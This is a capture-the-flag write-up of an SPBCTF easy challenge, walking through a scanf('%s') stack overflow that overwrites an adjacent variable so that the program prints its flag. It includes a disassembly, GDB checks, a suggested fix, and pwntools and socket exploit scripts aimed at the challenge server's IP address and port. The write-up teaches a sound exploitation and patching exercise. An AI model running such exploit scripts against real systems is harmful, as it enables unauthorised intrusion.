# SPBCTF — 4-Easy Overflow 1

## Stack Buffer Overflow via Unbounded `scanf("%s", ...)` → Adjacent-Variable Overwrite

| | |
|---|---|
| **Binary** | `mc4` — ELF 64-bit, x86-64, **not stripped**, **with debug info**, **no PIE** |
| **Vulnerability** | Stack buffer overflow in `scanf("%s", word)` — no field width given |
| **Exploitation technique** | Data-oriented exploitation: overwrite the adjacent local variable `giveflag`, never touch the return address |
| **Compiler** | `clang version 9.0.0` (confirmed from the binary's own embedded debug info) |
| **Goal** | Make `strcmp(giveflag, "Yesss!")` return 0 so the program prints the flag itself |

This challenge is the direct sibling of a `gets()`-based overflow, but swaps the vulnerable call for `scanf("%s", ...)` and swaps the final check from a raw integer comparison to a `strcmp()`. Functionally it's the exact same idea — overflow a buffer just far enough to land on the *next* variable and give it the value the program is already looking for — so if this shape looks familiar, it should.

---

## 1. Binary Inspection

```text
$ file mc4
mc4: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
     interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, not stripped,
     with debug_info
```

```text
$ pwn checksec --file=mc4
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX unknown - GNU_STACK missing
PIE:        No PIE (0x400000)
Stack:      Executable
RWX:        Has RWX segments
```

That `NX: unknown - GNU_STACK missing` line is worth double-checking rather than taking at face value, since it reads as a contradiction next to "Stack: Executable" on the very next line. Reading the actual ELF program headers resolves it:

```bash
readelf -lW mc4 | grep GNU_STACK
```
```text
GNU_STACK      0x000000 0x0000000000000000 0x0000000000000000 0x000000 0x000000 RWE 0x10
```

The `GNU_STACK` segment is present (not missing) and explicitly flagged `RWE` — **Read, Write, and Execute**. So the two checksec lines aren't actually in conflict: NX really is disabled, the "unknown" label is just that particular checksec build misreading this segment's flags. For this specific exploit it doesn't matter either way — we're about to see that nothing here needs an executable stack — but it's a good habit to verify a security property directly from `readelf` rather than trust a single summary tool, especially when two lines of its own output seem to disagree.

| Protection | Status | Matters here? |
|---|---|---|
| **PIE** | Disabled (base `0x400000`) | No — but it *does* make every address in this write-up fixed and reusable, which is convenient |
| **Stack Canary** | None | No — we never reach far enough to need one |
| **NX** | **Disabled** (confirmed `RWE` stack) | No — we don't inject or run any code |
| **RELRO** | Partial | No — we never touch the GOT |

### Symbols and debug info

The binary is unstripped and carries full DWARF debug info, so we don't have to reverse-engineer variable names or types — we can read them directly:

```bash
readelf --debug-dump=info mc4 | grep -A3 DW_TAG_variable
```
```text
DW_AT_name: giveflag   DW_AT_location: DW_OP_fbreg -8     (array of 4 chars)
DW_AT_name: word       DW_AT_location: DW_OP_fbreg -272   (array of 256 chars)
```

That single `readelf` command tells us, with certainty rather than inference:

```c
char giveflag[4];     // at rbp - 0x8
char word[256];       // at rbp - 0x110   (-272 decimal = -0x110)
```

and even which compiler built it:

```bash
readelf --debug-dump=info mc4 | grep producer
```
```text
DW_AT_producer: clang version 9.0.0-2~ubuntu18.04.2 (tags/RELEASE_900/final)
```

(The `GCC: (Ubuntu 7.5.0...)` string also visible in `strings mc4` comes from the pre-built C runtime startup objects the linker pulled in, not from `mc4.c` itself — a small but good reminder that a `.comment` section can carry more than one compiler's fingerprint in the same binary.)

---

## 2. Reconstructed Source

Combining the DWARF variable info, the `.rodata` strings, and the disassembly in the next section gives us an exact reconstruction — not a guess:

```c
#include <stdio.h>
#include <string.h>

int main() {
    char giveflag[4] = "No.";      // exactly 3 chars + NUL — fits the 4-byte array precisely
    char word[256];

    printf("What's your favorite word? ");
    scanf("%s", word);

    if (strcmp(giveflag, "Yesss!") == 0) {
        printf("Flag is: spbctf{*********************}\n");
    } else {
        printf("Good, but i won't give you flag.\n");
    }

    return 0;
}
```

### The vulnerability, in one line

```c
scanf("%s", word);
```

`%s` in `scanf` without a maximum field width reads an entire whitespace-delimited token **with no length limit** — it keeps writing bytes into `word` until it hits a space, tab, newline, or EOF, regardless of how far past `word[256]` that takes it.

This is the exact same category of bug as `gets()` (CWE-120, unbounded copy into a fixed-size buffer) wearing a different name. People who know to avoid `gets()` sometimes reach for `scanf("%s", ...)` as if it were automatically safer — it isn't, unless you give it a width (`scanf("%255s", word)`).

### Why this is interesting

The program's entire security decision is:

```c
if (strcmp(giveflag, "Yesss!") == 0) {
    // print the flag
}
```

`giveflag` is initialized to `"No."` and is never written to by any legitimate code path — `word` is the only thing `scanf` touches. The only way `giveflag` can ever become `"Yesss!"` is if something *outside* the program's intended logic writes there. That's exactly what the overflow gives us.

---

## 3. Full Disassembly of `main()`

```asm
0000000000400580 <main>:
  400580: push   rbp
  400581: mov    rbp,rsp
  400584: sub    rsp,0x120                      ; 288 bytes of locals

  ; ---- initialize main's own return value --------------------------------
  40058b: mov    DWORD PTR [rbp-0x4],0x0        ; `return 0;` staged early

  ; ---- initialize giveflag[4] = "No." --------------------------------------
  400592: mov    eax,DWORD PTR ds:0x4006a4      ; read 4 raw bytes directly from .rodata
  400599: mov    DWORD PTR [rbp-0x8],eax        ; giveflag = those 4 bytes

  ; ---- prompt ---------------------------------------------------------------
  40059c: movabs rdi,0x4006a8                   ; "What's your favorite word? "
  4005a6: mov    al,0x0
  4005a8: call   400460 <printf@plt>

  ; ---- the vulnerable read -----------------------------------------------------
  4005ad: lea    rsi,[rbp-0x110]                ; &word     <- our buffer
  4005b4: movabs rdi,0x4006c4                   ; "%s"
  4005be: mov    DWORD PTR [rbp-0x114],eax      ; (compiler temp, saves printf's return value — unused)
  4005c6: call   400480 <scanf@plt>

  ; ---- the comparison that decides everything --------------------------------
  4005cb: lea    rdi,[rbp-0x8]                  ; &giveflag  <- our target
  4005cf: mov    esi,0x4006c7                   ; "Yesss!"
  4005d4: mov    DWORD PTR [rbp-0x118],eax      ; (compiler temp, saves scanf's return value — unused)
  4005da: call   400470 <strcmp@plt>
  4005df: cmp    eax,0x0
  4005e2: jne    4005fe <main+0x7e>              ; not equal -> failure branch

  ; ---- success branch --------------------------------------------------------
  4005e8: movabs rdi,0x4006ce                   ; "Flag is: spbctf{*********************}\n"
  4005f2: mov    al,0x0
  4005f4: call   400460 <printf@plt>
  4005f9: jmp    40060f <main+0x8f>

  ; ---- failure branch -----------------------------------------------------------
  4005fe: movabs rdi,0x4006f6                   ; "Good, but i won't give you flag.\n"
  400608: mov    al,0x0
  40060a: call   400460 <printf@plt>

  40060f: mov    eax,DWORD PTR [rbp-0x4]        ; return value
  400612: add    rsp,0x120
  400619: pop    rbp
  40061a: ret
```

### How `giveflag` gets its initial value — a nice illustration of "no PIE"

```asm
mov eax,DWORD PTR ds:0x4006a4
mov DWORD PTR [rbp-0x8],eax
```

This is doing something slightly unusual: instead of loading the 4 characters `'N','o','.','\0'` as an encoded immediate the way most small string initializations look, the compiler just points directly at the 4 bytes that already exist, verbatim, inside `.rodata` (as part of the longer printf-format-string region) and copies them as a raw 32-bit value. This only works as a **bare absolute address** (`ds:0x4006a4`, no base register, no `RIP`-relative addressing) because the binary is **non-PIE** — the address `0x4006a4` is a link-time constant that will be at that exact spot in memory on every single run. Under PIE, this same operation would have to be written as `lea`+`rip`-relative addressing instead, because the real address wouldn't be known until load time.

Confirming the bytes at `0x4006a4` from the raw `.rodata` dump:

```text
4006a4: 4e 6f 2e 00    ->  'N' 'o' '.' '\0'
```

Read as a little-endian 32-bit integer, that's `0x002e6f4e` — which is *also* exactly the ASCII string `"No."`. The compiler is reusing a substring that happened to already exist nearby (the end of a different string entirely) rather than emitting a second, separate copy of the same 4 bytes — a small, genuinely clever linker/compiler space optimization that's easy to miss unless you go look at the raw bytes.

### Finding both addresses we actually need

```asm
lea rsi,[rbp-0x110]     ; &word, passed into scanf
...
lea rdi,[rbp-0x8]       ; &giveflag, passed into strcmp
```

```text
word     = [rbp - 0x110]
giveflag = [rbp - 0x008]
```

— matching the DWARF debug info exactly (`-272` and `-8`), which is reassuring: two independent sources (raw disassembly and the compiler's own debug metadata) agree.

### The comparison itself

```asm
lea rdi,[rbp-0x8]        ; arg1 = &giveflag
mov esi,0x4006c7         ; arg2 = &"Yesss!"
call strcmp@plt
cmp eax,0x0
jne 4005fe                ; not 0 -> failure
```

`strcmp()` returns `0` exactly when its two arguments are equal as NUL-terminated C strings — byte-for-byte equal up to (and including) the terminator. `jne` takes the failure branch whenever `strcmp` returns anything other than 0. So the one and only thing standing between us and the flag is: **make the bytes at `giveflag`, read as a C string, equal `"Yesss!"`.**

One detail worth noting immediately: the comparison target `"Yesss!"` is sitting in plain `.rodata`, which means it is **trivially recoverable with `strings mc4` alone** — no disassembly required. The "secret" the program checks against was never actually secret. (The overflow is still required, though — `strings` tells you *what* value you need, not *how* to get it into `giveflag`, since nothing in the program's normal control flow ever writes there.)

---

## 4. Calculating the Offset

From the disassembly (and confirmed by DWARF):

```text
word     starts at rbp - 0x110   (-272 decimal)
giveflag starts at rbp - 0x008   (  -8 decimal)
```

```text
offset = (-8) - (-272) = 264
```

So **byte 265 of our input is the first byte that lands on `giveflag`.**

```text
Higher addresses
+-------------------------------+
| Saved Return Address            |   [rbp + 0x8]
+-------------------------------+
| Saved RBP                       |   [rbp + 0x0]
+-------------------------------+
| main's own return-value slot    |   [rbp - 0x4]   (4 bytes)
+-------------------------------+
| giveflag[4]                     |   [rbp - 0x8]   <- target
+-------------------------------+
| 8 bytes of compiler padding       |
+-------------------------------+
| (3 unused compiler temp dwords) |   [rbp - 0x114..0x11c]  (scanf/printf return-value spills)
+-------------------------------+
| word[256]                       |   [rbp - 0x110]  <- scanf() writes here
+-------------------------------+
Lower addresses
```

Two numbers worth calling out explicitly, because they repeat a lesson that's worth internalizing every time you face a fresh binary:

1. **`word` is declared as 256 bytes, but the true distance to the target is 264 bytes** — 8 bytes more. Exactly like a buffer declared `char[40]` sometimes sitting 40 bytes from its neighbor purely by compiler coincidence, here the compiler inserted an 8-byte alignment gap between `word` and `giveflag` that has nothing to do with either variable's declared size. **The only number that matters is the one measured from the disassembly — `272 - 8 = 264` — never the declared array size.**
2. **The compiler's own temporary spill slots** (`[rbp-0x114]` and `[rbp-0x118]`, used to stash `printf`'s and `scanf`'s return values, which this unoptimized build never actually reads again) sit at *even lower* addresses than `word` itself. They're harmless dead storage, but they're a good reminder that a function's real stack frame usually contains more than just the variables you declared — the compiler is free to tuck its own bookkeeping anywhere it likes.

---

## 5. Building the Payload

We need:

1. **264 bytes of padding** to fill `word` and the alignment gap.
2. **`"Yesss!"` (6 bytes)** written starting exactly at `giveflag`.

```python
payload = b"A" * 264 + b"Yesss!"
```

### Why we don't need to send a terminating NUL ourselves — but why one still appears

This is the one genuinely different detail compared to a `gets()`-based overflow. `gets()` stops at a newline that it *reads but discards*, then writes a NUL terminator of its own immediately after the last character it copied. `scanf("%s", ...)` behaves the same way in this respect: it stops at the first whitespace character (space, tab, or newline) or at EOF, and — just like `gets()` — it **never writes that whitespace character into the buffer**, writing a NUL terminator there instead. So we never type a NUL ourselves; `scanf` supplies it automatically, exactly where we need it.

The one thing we must avoid is putting any whitespace *inside* the 270 bytes we actually want copied (264 padding bytes + 6-byte `"Yesss!"`) — a space or newline anywhere in there would end the token early. `"A"` and `"Yesss!"` are both whitespace-free, so a single contiguous send works perfectly.

### What actually lands in memory

```text
giveflag (4 bytes, rbp-0x8 .. rbp-0x5):      'Y' 'e' 's' 's'
ret-value slot (4 bytes, rbp-0x4 .. rbp-0x1): 's' '!' 0x00 0x00
                                               ^^^ ^^^ ^^^^  ^^^^
                                               |   |   |     `- untouched, still 0 from
                                               |   |   |        `mov DWORD PTR [rbp-0x4],0x0`
                                               |   |   `- the NUL scanf appends automatically
                                               |   `- 6th character of "Yesss!"
                                               `- 5th character of "Yesss!"
```

`strcmp(giveflag, "Yesss!")` only ever reads up to and including the first NUL byte in each string — and both now contain exactly `"Yesss!\0"` at the same address range, so the comparison succeeds regardless of what happens to sit in memory afterward.

**A genuinely fun, fully-determined side effect:** our 7-byte write (`"Yesss!\0"`) only overwrites 3 of `main`'s own 4-byte return-value slot (`rbp-0x4`, `rbp-0x3`, `rbp-0x2`), leaving the 4th byte (`rbp-0x1`) exactly as the prologue initialized it — zero. Reading those 4 bytes back as the little-endian integer that becomes `main`'s return value: `0x73 0x21 0x00 0x00` → `0x00002173`. A process's exit status, as reported by a shell, is only the low 8 bits of that value, i.e. `0x73 = 115`. So running this exploit and then checking `echo $?` afterward would show **exit code 115** — a direct, independently verifiable consequence of exactly how many bytes of `"Yesss!\0"` spill into the adjacent `ret` slot. It changes nothing about whether the flag prints (the `if` already fired and `printf` already ran long before `main` returns), but it's a satisfying way to confirm, byte for byte, that this analysis of the stack layout is exactly right.

---

## 6. Verifying with GDB

Because the binary is **non-PIE**, every address below is a fixed, reusable constant — no need to compute anything relative to a runtime base.

```bash
gdb -q ./mc4
```

### Confirm the layout before touching anything

```gdb
(gdb) break *0x4005cb
(gdb) run
```

`0x4005cb` is `lea rdi,[rbp-0x8]` — the instruction immediately after `scanf()` returns, right before `strcmp` is called. At this exact point, `giveflag` already holds whatever our overflow wrote, and nothing has consumed it yet.

```gdb
What's your favorite word? AAAAAAAA...AAAAAAAAYesss!

Breakpoint 1, 0x00000000004005cb in main ()
(gdb) x/8bx $rbp-0x8
0x7ffffff...:  0x59  0x65  0x73  0x73  0x73  0x21  0x00  0x00
```

That's `Y e s s s ! \0 \0` — exactly the prediction from section 5, byte for byte.

```gdb
(gdb) x/s $rbp-0x8
"Yesss!"
```

Printed as a C string, `giveflag` now reads `"Yesss!"` — identical to the comparison target.

### Confirm the branch is actually taken

```gdb
(gdb) continue
```

```text
Flag is: spbctf{*********************}
```

(The asterisks above are not a redaction added for this write-up — that literal string, placeholders and all, is what's actually compiled into this particular copy of `mc4`'s `.rodata`. Against the real challenge server, the exact same technique lands on the exact same `printf` call, which would print the server's real flag instead.)

---

## 7. Exploit Scripts

### 7.1 Local, with `pwntools`

```python
#!/usr/bin/env python3
from pwn import *

context.clear(arch='amd64', os='linux')

OFFSET  = 264
TARGET  = b"Yesss!"

payload = b"A" * OFFSET + TARGET

io = process('./mc4')
io.recvuntil(b"favorite word? ")
io.sendline(payload)
io.interactive()
```

### 7.2 Remote

```python
#!/usr/bin/env python3
from pwn import *

context.clear(arch='amd64', os='linux')

HOST = '109.233.56.90'
PORT = 11584        

OFFSET  = 264
TARGET  = b"Yesss!"

payload = b"A" * OFFSET + TARGET

io = remote(HOST, PORT)
io.recvuntil(b"favorite word? ")
io.sendline(payload)
print(io.recvall(timeout=5).decode(errors='replace'))
```

### 7.3 Dependency-free version (plain sockets)

```python
#!/usr/bin/env python3
import socket

HOST = '109.233.56.90'
PORT = 11584        

OFFSET  = 264
TARGET  = b"Yesss!"

payload = b"A" * OFFSET + TARGET + b"\n"   # newline just to flush scanf's token cleanly


def exploit():
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        print(s.recv(4096).decode(errors='replace'), end='')
        s.sendall(payload)

        while True:
            data = s.recv(4096)
            if not data:
                break
            print(data.decode(errors='replace'), end='')


if __name__ == '__main__':
    exploit()
```

All three send the identical 270-byte payload; only the transport differs.

---

## 8. Why This Is Data-Oriented Exploitation (Again)

Exactly as before: we never came close to the saved return address (which sits a further 12 bytes beyond `giveflag`, past `main`'s own return-value slot and the saved `RBP`). We stopped at the very first thing we reached — an ordinary 4-byte local array — and let the program's own, already-compiled `if (strcmp(...) == 0)` do the rest.

```text
Unbounded scanf("%s", word)
      |
      v
Overflow past word[256] (+ 8 bytes of padding)
      |
      v
Land exactly on giveflag[4]
      |
      v
Write "Yesss!\0" — matches the strcmp() target
      |
      v
main()'s own code calls the success branch
```

No shellcode, no ROP chain, no control-flow hijack of any kind was needed — which is also exactly why none of this binary's missing protections (no canary, executable stack, partial RELRO) actually mattered: **every one of them defends a target this exploit never goes near.** The only thing standing between "No." and the flag was four bytes.

---

## 9. Fixing the Vulnerability

Two independent fixes, for two independent weaknesses:

**1. The real bug — unbounded `scanf("%s", ...)`:**

```c
char word[256];
if (scanf("%255s", word) != 1) {
    return 1;
}
```

Giving `%s` an explicit maximum field width (one less than the buffer size, to leave room for the NUL terminator) makes `scanf` behave the same way `fgets()` does for `gets()` — it simply will not write past the limit you give it.

**2. The weaker, secondary issue — a hardcoded secret visible via `strings`:**

Comparing against a literal string compiled straight into `.rodata` means the "secret" is recoverable without running the program at all. If the intent is genuinely to gate something on a value the player has to *earn* rather than merely *read*, the comparison value shouldn't be a static string sitting unencrypted in the binary.

---

## 10. Summary

| Property | Value |
|---|---|
| Vulnerable call | `scanf("%s", word)` — no field width |
| Buffer | `char word[256]` at `[rbp-0x110]` |
| Target variable | `char giveflag[4]` at `[rbp-0x8]` |
| Initial value | `"No."` |
| Target value | `"Yesss!"` |
| Offset (buffer start → target) | **264 bytes** |
| Bytes written | 6 (`"Yesss!"`) + an automatic NUL from `scanf` |
| Control-flow hijack required? | **No** |
| Exploitation category | Data-oriented exploitation |
| Secondary weakness | Comparison target recoverable via `strings` alone |

### Final payload

```python
b"A" * 264 + b"Yesss!"
```

### Core lesson

`gets()` isn't the only "obviously dangerous" function worth watching for — `scanf("%s", ...)` without a width specifier is exactly as unbounded, just less famous for it. And once again: the overflow didn't need to go anywhere near the return address to be useful. The very next variable in memory was enough.

---

## 11. Knowledge Check

**Q1. Is `scanf("%s", word)` actually as dangerous as `gets(word)`?**
Yes — without a field width, `%s` has no concept of the destination buffer's size and will write past it exactly like `gets()` would. The fix in both cases is the same idea: give the function an explicit maximum length (`fgets()`'s size argument, or `scanf`'s `%255s`).

**Q2. Where did the number 264 come from?**
From the disassembly and the binary's own debug info, not from the declared array size: `word` sits at `[rbp-0x110]` (-272) and `giveflag` sits at `[rbp-0x8]` (-8). `272 - 8 = 264`. The 256-byte array size only accounts for 256 of those 264 bytes — the remaining 8 are compiler padding that has nothing to do with the source code.

**Q3. We only sent 6 bytes (`"Yesss!"`) to fill a comparison that needs 7 (`"Yesss!\0"`) — how does that work?**
`scanf("%s", ...)` always appends a NUL terminator itself immediately after the last character it reads, the same way `gets()` does. We never type the NUL; the function supplies it for us, landing exactly where we need it.

**Q4. Did finding `"Yesss!"` with `strings mc4` make the overflow unnecessary?**
No — `strings` tells you *what* value `giveflag` needs to equal, but nothing in the program's normal execution ever writes to `giveflag` after it's initialized to `"No."`. The overflow is still the only way to actually deliver that value into memory.

**Q5. This binary has an executable, unprotected stack (NX disabled) — why didn't we use it to run shellcode?**
Because we didn't need to. The flag is already printed by code that exists in the binary; all we had to do was make an existing `if` condition true. Reaching for shellcode here would be solving a harder problem than the challenge actually poses.

**Q6. Why did we double-check `readelf` instead of trusting `checksec`'s "NX unknown" line?**
Tooling summaries can occasionally be ambiguous or wrong about edge cases (here, two lines of the same tool's output appeared to disagree). Reading the ELF program headers directly removed any doubt: the `GNU_STACK` segment is explicitly `RWE`, so NX really is off.

---

## 12. Conclusion

`mc4` packages the same core idea as any introductory "overwrite a variable, not a return address" challenge, but dresses it in `scanf`/`strcmp` instead of `gets`/integer-comparison — proof that the *pattern* (unbounded write into a buffer, with something security-relevant sitting a fixed, measurable distance away in the same stack frame) is what to look for, not any one specific function name. Once `word`'s 256 bytes and the compiler's own 8 bytes of padding are accounted for, the remaining 6 bytes of `"Yesss!"` were all it took to turn `"No."` into a flag.
